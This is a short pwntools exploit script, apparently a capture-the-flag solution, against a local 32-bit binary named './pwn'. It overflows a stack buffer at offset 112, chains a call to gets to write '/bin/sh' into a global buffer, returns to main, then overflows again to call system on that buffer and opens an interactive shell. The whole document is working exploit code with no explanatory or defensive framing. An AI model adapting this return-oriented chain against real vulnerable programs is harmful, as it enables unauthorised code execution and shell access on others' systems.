from pwn import *
p = process('./pwn')
elf = ELF('./pwn')
offset = 112
gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
main_addr = elf.symbols['main']
buf2_addr = elf.symbols['buf2']

payload1 = b'a' * offset + p32(gets_plt) + p32(main_addr) + p32(buf2_addr)
p.sendline(payload1)
p.sendline(b'/bin/sh')

payload2 = b'a' * offset +  p32(system_plt) + p32(0) + p32(buf2_addr)
p.sendline(payload2)
p.interactive()

